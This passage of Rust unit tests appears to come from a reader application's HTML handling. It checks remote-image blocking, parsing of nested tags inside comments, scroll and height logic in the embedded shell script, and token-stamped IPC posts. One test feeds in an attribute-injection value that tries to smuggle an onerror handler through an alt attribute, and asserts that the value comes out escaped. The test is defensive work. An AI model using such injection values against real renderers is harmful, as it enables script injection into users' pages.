        // the alt text is one escaped value: no attribute comes of it
        let h = "<img src=\"http://e.x/a.png\" alt='x\" onerror=\"y'>";
        let o = blocked_images(h);
        assert!(o.contains("aria-label=\"x&quot; onerror=&quot;y\""), "{o}");
        assert!(o.contains("<img data-blocked=\"1\" data-blocked-src=\"http://e.x/a.png\" role=\"img\""), "the label sits where alt was: {o}");
        // a name without a value and an alt-less picture
        assert!(blocked_images("<img src=http://e.x/a.png>").contains("data-blocked-src=http://e.x/a.png"));
    }

    #[test]
    fn quiet_remote_handles_overlapping_nested_tags_in_comments_without_panicking() {
        // S03 regression: a nested image-like tag inside a quoted attribute inside commented HTML
        // must not panic in the second (!faithful) pass when tag ranges overlap.
        let h = "<!-- <img alt=\"<img src=https://a.test/1.png>\" src=\"https://b.test/2.png\"> -->";
        let o = super::quiet_remote(h);
        assert!(!o.contains(" src=\"https://b.test/2.png\""), "outer src blocked: {o}");
        assert!(!o.contains(" src=https://a.test/1.png"), "inner src blocked: {o}");
        assert!(o.contains("data-blocked-src=\"https://b.test/2.png\""), "{o}");
        assert!(o.contains("data-blocked-src=https://a.test/1.png"), "{o}");
    }
}

#[cfg(test)]
mod gtk_post_tests {
    use super::{stamp_post, PLAIN_POST, SHELL_JS};

    /// Only Servo, which paints no scrollbars, gets the shell's own; the system engines draw
    /// theirs (`scrollbar_css`) and their shell never makes them.
    #[test]
    fn the_shells_own_scrollbars_are_servos_alone() {
        assert!(SHELL_JS.contains("frameRO=false,hbRGB=null,"));
        for guard in ["function hbFit(f){if(!hbRGB)return false;", "function hbPlace(show){if(!hbRGB)return;", "function hbSoon(){if(!hbRGB||hbQ)return;"] {
            assert!(SHELL_JS.contains(guard), "{guard}");
        }
        assert!(super::shell_html().contains("hbRGB=null,"));
        #[cfg(feature = "servo-reader")]
        {
            let servo = super::servo_shell_html(&crate::ui::webview::servo::token().unwrap(), false);
            assert!(servo.contains("frameRO=true,hbRGB=[\"138,138,138\",\"154,154,154\"],") && !servo.contains("hbRGB=null"));
        }
    }

    #[test]
    fn syncing_the_vertical_position_keeps_the_pages_sideways_pan() {
        // a wide page in a conversation is panned sideways by the user; the reader's vertical sync
        // (`at`, `ov`) must not snap it back to 0
        assert!(SHELL_JS.contains("function vTo(f,y){var e=gDE.call(f.contentDocument);f.contentWindow.scrollTo(gSL.call(e)||0,y)}"));
        assert!(SHELL_JS.contains("vTo(f,atY)") && SHELL_JS.contains("vTo(cur,y)"));
        assert!(!SHELL_JS.contains("scrollTo(0,y)") && !SHELL_JS.contains("scrollTo(0,atY)"));
    }

    #[test]
    fn conversation_height_measures_descendants_of_stretched_out_of_flow_boxes() {
        // Bulwark #2197: a positioned wrapper with both top and bottom set stretches with the frame
        // rather than its content; height() skips that box and measures its descendants through
        // saved prototype getters so conversation frames neither clip nor grow step by step.
        assert!(SHELL_JS.contains("gFEC=Object.getOwnPropertyDescriptor(EP,'firstElementChild').get"));
        assert!(SHELL_JS.contains("gNES=Object.getOwnPropertyDescriptor(EP,'nextElementSibling').get"));
        let h = &SHELL_JS[SHELL_JS.find("function height(f,asked,content)").unwrap()..SHELL_JS.find("// only the vertical position").unwrap()];
        // the computed style has pixels for an auto inset: every positioned box would count as stretched
        assert!(h.contains("str=pos&&stretched(el)") && !h.contains("s.bottom"), "{h}");
        assert!(h.contains("if((out||pos)&&!str)"), "{h}");
        assert!(h.contains("st.push([el,out||pos])"), "{h}");
        assert!(!h.contains("qsa.call(d,'body *')"), "flat scan misses non-positioned descendants: {h}");
    }

    #[test]
    fn both_shell_scripts_post_with_the_token_on_linux() {
        // the shell's and the body menu's scripts each post once through the same plain function,
        // and both are stamped: the menu's unstamped `ctx:` was dropped by the Linux IPC check (L1)
        for js in [SHELL_JS, crate::ui::body_menu::JS] {
            assert_eq!(js.matches(PLAIN_POST).count(), 1);
            let stamped = stamp_post(js, "n0nce");
            assert!(!stamped.contains(PLAIN_POST));
            assert!(stamped.contains("document.currentScript.remove();function post(m){try{window.ipc.postMessage(\"n0nce\"+m)}catch(e){}}"));
        }
    }
}
